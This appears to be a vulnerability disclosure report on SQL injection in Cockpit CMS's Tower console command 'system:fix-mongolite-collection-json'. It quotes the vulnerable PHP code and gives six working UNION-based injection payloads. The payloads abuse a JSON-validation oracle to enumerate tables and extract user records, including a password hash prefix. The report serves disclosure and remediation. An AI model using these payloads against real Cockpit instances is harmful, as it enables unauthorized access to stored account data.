# Cockpit CMS: SQL Injection via Tower Console Endpoint


## Root Cause

![FixMongoLiteCollectionJson.php source code](../evidence/image1.png)

```
protected function execute(InputInterface $input, OutputInterface $output): int {

        $fix = $input->getOption('fix');
        $db = $input->getArgument('db') ?: 'system';
        $collection = $input->getArgument('collection') ?: 'log';
        
        // ensure .sqlite extension
        if (!str_ends_with($db, '.sqlite')) {
            $db .= '.sqlite';
        }

        $dbPath = $this->app->path("#storage:data/{$db}");

        if (!$dbPath || !file_exists($dbPath)) {
            $output->writeln("<error>Database '{$db}' not found!</error>");
            return Command::FAILURE;
        }

        try {
            $pdo = new PDO("sqlite:$dbPath");
            $pdo->setAttribute(PDO::ATTR_ERRMODE, PDO::ERRMODE_EXCEPTION);
        } catch (\PDOException $e) {
            $output->writeln('<error>Connection failed: ' . $e->getMessage() . '</error>');
            return Command::FAILURE;
        }

        $output->writeln("Scanning '{$collection}' collection in {$db}...");

        // We select rowid and document. We refrain from using any JSON functions in SQL 
        // to avoid triggering the "malformed JSON" error during fetch.
        $stmt = $pdo->query("SELECT rowid as id, document FROM {$collection}");

```

The <collection> argument receives no equivalent validation. It is passed into a SQL statement unescaped, allowing an attacker to break out of the intended collection-name context and inject arbitrary SQL via UNION SELECT, SQL comments (--), and inline comment tokens (/**/) used to avoid whitespace-based filtering.

In this instance, system.sqlite itself was found to contain both the users and api_keys tables, so the single-database constraint did not meaningfully limit impact.

## The "Malformed JSON" Oracle

The system:fix-mongolite-collection-json command is a diagnostic tool intended to scan a collection's underlying SQLite rows and flag any that fail to parse as valid JSON (likely to catch data corruption). This behavior was repurposed as a data-exfiltration oracle:
	• Any SQL-injected value that is not valid JSON (e.g. table names, schema text, SQL error strings) fails the tool's internal JSON parse check, is classified as "malformed," and is echoed back in the response (first 100 characters).
	• Rows holding valid JSON (i.e. real application data, such as a user document) parse successfully and are therefore not echoed, the tool reports "No malformed JSON found," even though the row was actually read.
	• This was bypassed by concatenating a single invalid character onto the row value in SQL (document || 'x'), which deliberately breaks JSON parsing for that value, causing the full (now-corrupted-by-one-character) document to be echoed via the same "malformed" branch.
This quirk is not a separate vulnerability, it is a side effect of the diagnostic tool's own error handling, incidentally exploited here as the exfiltration channel for the underlying SQL injection. It is documented because it is what makes full-row extraction possible through this specific command, and is worth being aware of if the command is retained after a SQLi fix.


## Proof of Concept

All requests sent as authenticated superadmin, with a valid session cookie and X-CSRF-TOKEN header, to POST /system/tower/exec (Content-Type: application/json).

### Step 1: Confirm injection / column count

```
{"command":"tower system:fix-mongolite-collection-json system log/**/WHERE/**/1=0/**/UNION/**/SELECT/**/1,'SQLI_CONFIRMED_7f3a{'--"}
```

Request & response in burp:
![Request & response in burp:](../evidence/image2.png)


Response confirmed the injected marker string was echoed back as a "malformed" row, proving the UNION executed server-side.

### Step 2:  Enumerate tables in system.sqlite

```
{"command":"tower system:fix-mongolite-collection-json system log/**/WHERE/**/1=0/**/UNION/**/SELECT/**/1,name/**/FROM/**/sqlite_master/**/WHERE/**/type='table'--"}
```
![Tables Enumeration](../evidence/image3.png)


### Step 3: Attempt pivot to a different database file

```
{"command":"tower system:fix-mongolite-collection-json accounts users;SELECT/**/'PIVOT_TEST_9f2c'--"}
```

![Response error](../evidence/image4.png)

Response: "Database 'accounts.sqlite' not found!", confirms the database argument is validated, bounding this injection to explicitly valid .sqlite files.

### Step 4: Retrieve schema for users

```
{"command":"tower system:fix-mongolite-collection-json system log/**/WHERE/**/1=0/**/UNION/**/SELECT/**/1,sql/**/FROM/**/sqlite_master/**/WHERE/**/name='users'--"}
```

![User Schema](../evidence/image5.png)

Returned: CREATE TABLE \users` ( id INTEGER PRIMARY KEY AUTOINCREMENT, document TEXT )`.


### Step 5: Extract users.document (initial attempt, suppressed by the oracle)

```
{"command":"tower system:fix-mongolite-collection-json system log/**/WHERE/**/1=0/**/UNION/**/SELECT/**/1,document/**/FROM/**/users--"}
```

![User Document](../evidence/image6.png)

Returned: "Scanned 3 rows. No malformed JSON found.", rows were read, but suppressed because the data is valid JSON (see Section 4).


### Step 6: Bypass the oracle by corrupting JSON syntax via SQL concatenation

```
{"command":"tower system:fix-mongolite-collection-json system log/**/WHERE/**/1=0/**/UNION/**/SELECT/**/1,document||'x'/**/FROM/**/users--"}
```

![Response text](../evidence/image7.png)

Returned all 3 user documents (first 100 characters each), including:
```
{"active":true,"user":"admin","name":"Admin","email":"admin@test.com","password":"$2y$12$RGJ9NDLtX6p...
{"active":true,"user":"test","email":"test@user.local","role":"admin","theme":"auto","i18n":"en","_m...
{"active":true,"user":"user","email":"user@cockpit.local","role":"member","theme":"auto","i18n":"en"...
```
This confirms retrieval of the bcrypt password hash prefix for the admin account, and confirms all three test accounts' documents are fully readable this way.



